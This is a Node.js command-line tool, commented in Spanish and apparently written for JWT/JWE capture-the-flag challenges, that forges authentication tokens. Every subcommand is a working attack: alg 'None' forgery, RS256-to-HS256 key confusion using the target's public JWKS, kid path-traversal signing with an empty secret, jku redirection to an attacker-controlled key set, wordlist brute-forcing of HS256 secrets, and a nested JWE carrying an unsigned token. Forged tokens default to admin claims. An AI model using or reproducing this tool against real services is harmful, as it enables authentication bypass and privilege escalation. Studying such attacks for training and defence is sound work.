#!/usr/bin/env node
/**
 * candela-jwt.js - forja de tokens para los retos JWT/JWE (sin dependencias). Equivalente didáctico a jwt_tool.
 *
 *  decode <jwt>
 *  none <jwt> [claimsJson]                 -> alg "None" (bypass de lista negra case-sensitive)
 *  confusion <baseUrl> <jwt> [claimsJson]  -> RS256->HS256 firmando con el PEM SPKI de /.well-known/jwks.json
 *  kid <jwt> <kid> <secret> [claimsJson]   -> HS256 con kid controlado (ej: ../../../dev/null y secreto "")
 *  jku <jwt> <jkuUrl> <key.pem> [claims]   -> RS256 con jku apuntando a tu JWKS (usa jwks <pub.pem> para generarlo)
 *  jwks <pub.pem> [kid]                    -> imprime un JWKS con tu llave pública
 *  crack <jwt> <wordlist>                  -> fuerza bruta de secreto HS256 (o usa: hashcat -m 16500 jwt.txt wordlist)
 *  sign-hs <secret> '<headerJson>' '<payloadJson>'
 *  nested-jwe <baseUrl> '<innerPayloadJson>' -> JWE(RSA-OAEP-256,A256GCM) hacia el servidor con JWS interno alg none
 *
 * claimsJson por defecto: {"sub":1,"username":"admin","role":"admin"}
 */
const crypto = require('crypto');
const fs = require('fs');

const b64u = (b) => Buffer.from(b).toString('base64url');
const dec = (s) => JSON.parse(Buffer.from(s, 'base64url').toString());
const ADMIN = { sub: 1, username: 'admin', role: 'admin' };
const claims = (jwt, extra) => {
  const base = jwt ? dec(jwt.split('.')[1]) : {};
  const now = Math.floor(Date.now() / 1000);
  return { ...base, ...(extra ? JSON.parse(extra) : ADMIN), iat: now, exp: now + 3600 };
};
const build = (h, p, signer) => { const i = b64u(JSON.stringify(h)) + '.' + b64u(JSON.stringify(p)); return i + '.' + (signer ? b64u(signer(i)) : ''); };
const hs = (secret) => (i) => crypto.createHmac('sha256', secret).update(i).digest();
const jwksOf = async (base) => (await fetch(base.replace(/\/$/, '') + '/.well-known/jwks.json')).json();

const [cmd, ...a] = process.argv.slice(2);
const cmds = {
  decode: (t) => { const [h, p] = t.split('.'); console.log(JSON.stringify({ header: dec(h), payload: dec(p) }, null, 2)); },
  none: (t, c) => console.log(build({ alg: 'None', typ: 'JWT' }, claims(t, c))),
  async confusion(base, t, c) {
    const jwk = (await jwksOf(base)).keys.find((k) => k.use === 'sig');
    const pem = crypto.createPublicKey({ key: jwk, format: 'jwk' }).export({ type: 'spki', format: 'pem' });
    console.error('Secreto HMAC usado (PEM exacto, con \\n final):\n' + pem);
    console.log(build({ alg: 'HS256', typ: 'JWT', kid: jwk.kid }, claims(t, c), hs(pem)));
  },
  kid: (t, kid, secret, c) => console.log(build({ alg: 'HS256', typ: 'JWT', kid }, claims(t, c), hs(secret || ''))),
  jku: (t, url, keyFile, c) => console.log(build({ alg: 'RS256', typ: 'JWT', kid: 'attacker', jku: url }, claims(t, c), (i) => crypto.sign('sha256', Buffer.from(i), fs.readFileSync(keyFile)))),
  jwks: (pub, kid = 'attacker') => console.log(JSON.stringify({ keys: [{ ...crypto.createPublicKey(fs.readFileSync(pub)).export({ format: 'jwk' }), kid, use: 'sig', alg: 'RS256' }] })),
  crack(t, wl) {
    const [h, p, s] = t.split('.');
    for (const w of fs.readFileSync(wl, 'utf8').split(/\r?\n/)) if (w && b64u(hs(w)(h + '.' + p)) === s) return console.log('SECRETO ENCONTRADO: ' + w);
    console.log('No encontrado en la wordlist');
  },
  'sign-hs': (secret, h, p) => console.log(build(JSON.parse(h), JSON.parse(p), hs(secret))),
  async 'nested-jwe'(base, inner) {
    const enc = (await jwksOf(base)).keys.find((k) => k.use === 'enc');
    const jws = build({ alg: 'none', typ: 'JWT' }, JSON.parse(inner));
    const ph = b64u(JSON.stringify({ alg: 'RSA-OAEP-256', enc: 'A256GCM', cty: 'JWT', kid: enc.kid }));
    const cek = crypto.randomBytes(32), iv = crypto.randomBytes(12);
    const c = crypto.createCipheriv('aes-256-gcm', cek, iv);
    c.setAAD(Buffer.from(ph));
    const ct = Buffer.concat([c.update(jws), c.final()]);
    const ek = crypto.publicEncrypt({ key: crypto.createPublicKey({ key: enc, format: 'jwk' }), padding: crypto.constants.RSA_PKCS1_OAEP_PADDING, oaepHash: 'sha256' }, cek);
    console.error('JWS interno: ' + jws);
    console.log([ph, b64u(ek), b64u(iv), b64u(ct), b64u(c.getAuthTag())].join('.'));
  },
};
if (!cmds[cmd]) { console.log(fs.readFileSync(__filename, 'utf8').split('*/')[0]); process.exit(1); }
Promise.resolve(cmds[cmd](...a)).catch((e) => { console.error('Error:', e.message); process.exit(1); });
